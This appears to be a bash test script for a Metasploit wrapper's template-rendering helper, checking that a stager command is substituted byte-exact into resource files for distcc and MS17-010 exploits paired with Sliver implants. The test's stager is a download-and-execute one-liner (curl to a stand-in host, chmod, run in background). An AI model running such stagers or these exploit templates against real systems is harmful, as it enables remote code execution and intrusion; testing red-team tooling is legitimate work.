#!/usr/bin/env bash
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"; ROOT="$(dirname "$HERE")"
tmp="$(mktemp -d)"
printf 'set PAYLOAD cmd/unix/generic\nset CMD %%%%STAGE_CMD%%%%\nrun\n' > "$tmp/t.rc"
STAGE="$(printf 'curl -fsS http://x/a -o /tmp/a && chmod +x /tmp/a && (/tmp/a &) | tee "q"\n\\x')"
# Render via the wrapper's substitution helper (Step 3 extracts it as a function).
RENDERED="$(STAGE_CMD="$STAGE" bash "$ROOT/metasploit/msf_wrapper.sh" --render "$tmp/t.rc")"
# byte-exact: the command appears verbatim, token is gone, nothing mangled
grep -qF "set CMD $STAGE" <<<"$RENDERED" && echo PASS1 || { echo "FAIL exact"; exit 1; }
grep -q "STAGE_CMD" <<<"$RENDERED" && { echo "FAIL residual token"; exit 1; } || echo PASS2
# wrapper must not echo the rendered rc during a normal (non --render) run: Step 3 removes `cat "$TEMP_RC"`.
grep -q 'cat "\$TEMP_RC"' "$ROOT/metasploit/msf_wrapper.sh" && { echo "FAIL rc echo present"; exit 1; } || echo PASS3

# Task 5: render each real rc template with a metacharacter stager cmd; the
# payload line survives, the token is gone, and the command is byte-exact.
R1="$(STAGE_CMD="$STAGE" bash "$ROOT/metasploit/msf_wrapper.sh" --render "$ROOT/metasploit/rc/distcc_exec_sliver.rc")"
grep -qF "set PAYLOAD cmd/unix/generic" <<<"$R1" && echo PASS4 || { echo "FAIL distcc payload"; exit 1; }
grep -q "STAGE_CMD" <<<"$R1" && { echo "FAIL distcc residual token"; exit 1; } || echo PASS5
grep -qF "set CMD $STAGE" <<<"$R1" && echo PASS6 || { echo "FAIL distcc cmd not byte-exact"; exit 1; }

R2="$(STAGE_CMD="$STAGE" bash "$ROOT/metasploit/msf_wrapper.sh" --render "$ROOT/metasploit/rc/ms17_010_sliver.rc")"
grep -qF "set PAYLOAD windows/x64/exec" <<<"$R2" && echo PASS7 || { echo "FAIL ms17 payload"; exit 1; }
grep -q "STAGE_CMD" <<<"$R2" && { echo "FAIL ms17 residual token"; exit 1; } || echo PASS8
grep -qF "set CMD $STAGE" <<<"$R2" && echo PASS9 || { echo "FAIL ms17 cmd not byte-exact"; exit 1; }
